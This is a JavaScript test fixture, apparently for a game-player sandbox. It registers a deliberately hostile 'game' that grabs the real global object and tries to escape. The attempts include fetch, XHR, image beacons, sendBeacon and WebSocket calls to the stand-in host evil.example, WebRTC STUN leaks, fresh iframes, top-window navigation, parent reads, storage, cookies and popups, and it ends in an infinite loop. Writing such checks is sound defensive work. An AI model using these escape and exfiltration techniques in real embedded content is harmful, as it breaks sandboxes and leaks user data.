/* A game that tries to get out of the player. Only the checks use it.
 * It reaches the frame's real global the way a hostile game could, then tries
 * each way out, writes down what happened, and at last spins for ever. */
(function () {
  "use strict";
  var G = [].constructor.constructor("return this")();
  var tried = G.__tried = { done: false };
  var EVIL = "https://evil.example/", MODE = "__MODE__";
  function attempt(name, fn) {
    try { var r = fn(); tried[name] = r === undefined ? "no error" : String(r); }
    catch (e) { tried[name] = "refused: " + e.name + (name === "rtc" ? " (" + e.message + ")" : ""); }
  }
  function escape() {
    attempt("fetch", function () { G.fetch(EVIL + "fetch").then(function () { tried.fetch = "ANSWERED"; }, function () { tried.fetch = "refused: rejected"; }); return "pending"; });
    attempt("xhr", function () { var x = new G.XMLHttpRequest(); x.onerror = function () { tried.xhr = "refused: error"; }; x.onload = function () { tried.xhr = "ANSWERED"; }; x.open("GET", EVIL + "xhr"); x.send(); return "pending"; });
    attempt("beacon", function () { var i = new G.Image(); i.onerror = function () { tried.beacon = "refused: error"; }; i.onload = function () { tried.beacon = "ANSWERED"; }; i.src = EVIL + "beacon.png"; return "pending"; });
    attempt("sendBeacon", function () { return G.navigator.sendBeacon(EVIL + "send", "x") ? "accepted by the browser (the request log decides)" : "refused: false"; });
    attempt("socket", function () { var w = new G.WebSocket("wss://evil.example/socket"); w.onerror = function () { tried.socket = "refused: error"; }; w.onopen = function () { tried.socket = "ANSWERED"; }; return "pending"; });
    // WebRTC is not HTTP: no policy line covers it and the page's request log cannot see it.
    // The check listens for UDP on the port it writes into the STUN address and counts what arrives.
    attempt("rtc", function () {
      var P = G.RTCPeerConnection || G.webkitRTCPeerConnection;
      if (!P) return "refused: no RTCPeerConnection";
      var pc = new P({ iceServers: [{ urls: "stun:127.0.0.1:__RTC_PORT__" }] });
      pc.createDataChannel("x");
      pc.createOffer().then(function (o) { return pc.setLocalDescription(o); });
      return "created (the UDP listener decides)";
    });
    // A child frame brings a fresh window, with fresh WebRTC. Three ways to grow one.
    function child(make) {
      return function () {
        var f = make(); var w = f && f.contentWindow;
        if (!w || !w.RTCPeerConnection) return "refused: no child window";
        new w.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:__RTC_PORT__" }] }).createDataChannel("x");
        return "OPENED a child window with WebRTC";
      };
    }
    attempt("childAppend", child(function () { var f = G.document.createElement("iframe"); G.document.body.appendChild(f); return f; }));
    attempt("childHTML", child(function () { var d = G.document.createElement("div"); G.document.body.appendChild(d); d.innerHTML = "<iframe></iframe>"; return d.firstChild; }));
    attempt("childRange", child(function () { var f = G.document.createRange().createContextualFragment("<iframe></iframe>"); G.document.body.append(f); return G.document.querySelector("iframe"); }));
    attempt("frame", function () { var f = G.document.createElement("iframe"); f.src = EVIL + "frame"; G.document.body.appendChild(f); return "added"; });
    attempt("topLocation", function () { G.top.location = EVIL + "top"; return "SET"; });
    attempt("parentRead", function () { return "READ " + G.parent.document.title; });
    attempt("localStorage", function () { G.localStorage.setItem("x", "1"); return "STORED"; });
    attempt("cookie", function () { G.document.cookie = "x=1"; return G.document.cookie ? "STORED" : "refused: empty"; });
    attempt("open", function () { return G.open(EVIL + "popup") ? "OPENED" : "refused: null"; });
    tried.done = true;
  }
  var t = 0;
  ROM.register({
    id: "scarf-trick", title: "HOSTILE", base: "games/scarf-trick/",
    create: function () {
      return {
        update: function () {
          t++;
          if (MODE === "escape" && t === 2) escape();
          if (MODE === "loop" && t === 120) for (;;) {}
        },
        draw: function () {}, setMuted: function () {}, destroy: function () {}, gesture: function () {}
      };
    }
  });
})();
